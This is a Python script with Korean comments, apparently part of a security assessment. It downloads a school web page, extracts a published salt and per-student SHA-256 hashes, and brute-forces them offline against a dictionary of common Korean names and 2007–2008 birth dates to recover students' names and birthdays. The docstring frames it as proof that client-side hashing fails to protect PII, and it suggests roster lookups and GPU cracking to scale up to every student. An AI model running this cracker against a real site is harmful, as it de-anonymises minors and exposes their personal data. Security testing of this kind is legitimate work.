"""
2_crack_pii.py  ★핵심 검증★
공개된 솔트+해시로 학생 이름+생년월일을 오프라인 복원 시도(brute-force).
비파괴: 페이지 GET 1회 후 전부 로컬 계산. 서버에 아무 영향 없음.

검증 항목: "클라 해시가 PII를 실제로 지켜주는가" → 하나라도 복원되면 NO.

흔한 이름 사전이라 일부만 걸림(사전 크기 한계일 뿐, 결함은 동일).
실제 공격자는 (1) 명렬표로 이름 고정 → 생일만 brute, (2) GPU로 전체 사전 → 전교생.

실행: python3 2_crack_pii.py            # 기본 1반만, 빠름
      python3 2_crack_pii.py 1 2 3       # 1,2,3반
      python3 2_crack_pii.py all          # 전체(느림)
"""
import sys
import time
import hashlib
from common import fetch, extract_client_data, TARGET

# --- 흔한 한국 성/이름 (2007~2008년생 인기 이름 일부) ---
SUR = list("김이박최정강조윤장임한오서신권황안송전홍문양손배백허유남심노하곽성차주우구민류나")
GIVEN = ("민준 서준 예준 도윤 시우 주원 하준 지호 지후 준우 준서 건우 현우 우진 선우 서진 민재 현준 "
         "연우 유준 정우 승우 승현 준혁 은우 지훈 도현 민성 시윤 재윤 동현 성민 지환 태윤 민규 준영 "
         "승민 윤호 시현 서연 서윤 지우 서현 민서 하은 하윤 윤서 지유 지민 채원 수아 지아 지윤 은서 "
         "다은 예은 수빈 소율 예린 예원 지원 채은 유나 서영 은채 예진 수민 지안 시연 예나 유진 수연 "
         "윤아 하린 다인 소연 지수 민지 가은").split()
NAMES = [s + g for s in SUR for g in GIVEN]

# 생년월일 후보: 2007-01-01 ~ 2008-12-31 (실제론 명렬표로 더 좁힘)
DOBS = [f"{y}{m:02d}{d:02d}" for y in (2007, 2008) for m in range(1, 13) for d in range(1, 32)]


def crack(args):
    status, _, html = fetch(TARGET)
    data = extract_client_data(html)
    salt, hashes = data["salt"], data["hashes"]
    if not salt or not hashes:
        print("솔트/해시가 클라에 없음 → 이미 막힘. 종료.")
        return

    if args == ["all"]:
        classes = sorted({k.split("-")[1] for k in hashes}, key=int)
    elif args:
        classes = args
    else:
        classes = ["1"]

    targets = {k: v for k, v in hashes.items() if k.split("-")[1] in classes}
    print(f"솔트: {salt}")
    print(f"대상: {len(targets)}명  | 이름후보 {len(NAMES)} × 생일 {len(DOBS)} = "
          f"학생당 {len(NAMES)*len(DOBS):,} 조합")
    print("-" * 60)

    cracked, tries, t0 = [], 0, time.time()
    for key, target in targets.items():
        found = None
        suf = "|" + salt
        for nm in NAMES:
            pre = f"{key}|{nm}|"
            for dob in DOBS:
                tries += 1
                if hashlib.sha256((pre + dob + suf).encode()).hexdigest() == target:
                    found = (nm, dob)
                    break
            if found:
                break
        if found:
            nm, dob = found
            cracked.append((key, nm, dob))
            print(f"  [복원] {key:8s} -> {nm}  {dob[:4]}-{dob[4:6]}-{dob[6:]}")

    dt = time.time() - t0
    print("-" * 60)
    print(f"복원 {len(cracked)}/{len(targets)}명 | 시도 {tries:,} | {dt:.1f}s "
          f"({tries/dt/1000:.0f}k h/s, CPU 단일코어)")
    print("판정: 1명이라도 복원되면 = PII 보호 실패(취약).")


if __name__ == "__main__":
    crack(sys.argv[1:])
